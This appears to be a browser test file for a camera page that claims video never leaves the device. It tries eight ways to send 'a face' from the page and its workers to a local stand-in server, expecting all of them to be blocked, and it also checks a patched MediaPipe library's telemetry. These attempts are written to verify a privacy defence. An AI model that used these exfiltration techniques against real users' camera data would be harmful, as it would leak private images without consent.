// What the page promises: the video stays on the visitor's device and is never saved.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { createServer } from "node:http";
import { button, start, test, visit, workers } from "./visitor.js";

/** A server of someone else, which writes down everything that reaches it. */
async function elsewhere(t) {
  const reached = [], server = createServer((request, response) => {
    reached.push(`${request.method} ${request.url}`);
    response.end();
  });
  await new Promise(resolve => server.listen(0, "127.0.0.1", resolve));
  t.after(() => server.close());
  const there = `http://127.0.0.1:${server.address().port}/`;
  await fetch(`${there}test`); // it can be reached
  return { there, reached };
}

test("the browser itself stops the page from sending or loading anything beyond its own files", async t => {
  const { there, reached } = await elsewhere(t);
  const page = await visit(t);
  await page.evaluate(there => { // four ways a page could send a picture away
    window.stopped = [];
    addEventListener("securitypolicyviolation", event => window.stopped.push(event.effectiveDirective));
    fetch(`${there}fetch`, { method: "POST", body: "a face", mode: "no-cors" }).catch(() => {});
    navigator.sendBeacon(`${there}beacon`, "a face");
    new Image().src = `${there}image?a-face`;
    const form = document.createElement("form");
    Object.assign(form, { action: `${there}form`, method: "post", target: "_blank" });
    document.body.append(form);
    form.submit();
  }, there);
  await page.waitForFunction(() => window.stopped.length === 4).catch(() => {}); // the list below then says what is missing
  const stopped = await page.evaluate(() => window.stopped.sort());
  assert.deepEqual(stopped, ["connect-src", "connect-src", "form-action", "img-src"]);
  assert.deepEqual(reached, ["GET /test"]);
});

test("what works in the background, on the pictures of the face, can't send or load anything either", async t => {
  const { there, reached } = await elsewhere(t);
  const page = await visit(t, { film: "empty-room" });
  await button(page, "Start the camera").click();
  for (const worker of await workers(page, 2)) { // the reader, and the network that it starts
    const outcomes = await worker.evaluate(there => Promise.all([ // five ways a worker could send a picture away
      fetch(`${there}fetch`, { method: "POST", body: "a face", mode: "no-cors" }),
      new Promise((sent, refused) => {
        const request = Object.assign(new XMLHttpRequest(), { onload: sent, onerror: refused });
        request.open("POST", `${there}request`);
        request.send("a face");
      }),
      new Promise((sent, refused) => Object.assign(new EventSource(`${there}events`), { onopen: sent, onerror: refused })),
      new Promise((sent, refused) =>
        Object.assign(new WebSocket(`${there.replace("http", "ws")}socket`), { onopen: sent, onerror: refused })),
      new Promise(sent => sent(importScripts(`${there}script?a-face`))),
    ].map(attempt => attempt.then(() => "sent", () => "refused"))), there);
    assert.deepEqual(outcomes, Array(5).fill("refused"));
  }
  assert.deepEqual(reached, ["GET /test"]);
});

test("the face finder's library does not even try to report its use to Google", async t => {
  const library = readFileSync(new URL("../vendor/mediapipe/vision_bundle.mjs", import.meta.url), "utf8");
  const onceAMinute = "setInterval(()=>{this.flush()},6e4)";
  assert.equal(library.split(onceAMinute).length, 2, "the library has changed, and so must this test");
  const body = library.replace(onceAMinute, "(globalThis.report=()=>this.flush(),0)"); // it reports when this test says so
  const page = await visit(t, { film: "pulse-72" });
  await page.context().route("**/vision_bundle.mjs", route => route.fulfill({ contentType: "text/javascript", body }));
  await start(page);
  const outcomes = await Promise.all((await workers(page, 2)).map(worker => worker.evaluate(async () => {
    if (!globalThis.report) return "no such library here";
    const tried = [];
    addEventListener("securitypolicyviolation", ({ blockedURI }) => tried.push(blockedURI));
    globalThis.report();
    await new Promise(resolve => setTimeout(resolve, 300));
    return tried;
  })));
  assert.deepEqual(outcomes, [[], "no such library here"]);
});
